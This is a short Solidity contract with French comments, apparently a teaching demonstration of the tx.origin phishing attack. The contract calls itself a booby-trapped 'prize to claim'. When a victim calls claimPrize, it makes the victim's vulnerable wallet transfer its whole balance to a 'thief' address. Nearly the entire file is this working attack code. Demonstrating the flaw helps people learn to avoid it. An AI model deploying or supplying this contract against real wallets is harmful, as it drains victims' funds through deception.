// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IWallet {
    function transferTo(address payable to, uint256 amount) external;
}

/// Contrat piégé : il se fait passer pour un « lot à réclamer ».
contract TxOriginAttacker {
    IWallet public immutable wallet;
    address payable public immutable thief;

    constructor(address _wallet, address payable _thief) {
        wallet = IWallet(_wallet);
        thief = _thief;
    }

    function claimPrize() external {
        // Quand la victime appelle cette fonction, c'est CE contrat qui appelle le wallet.
        wallet.transferTo(thief, address(wallet).balance);
    }
}
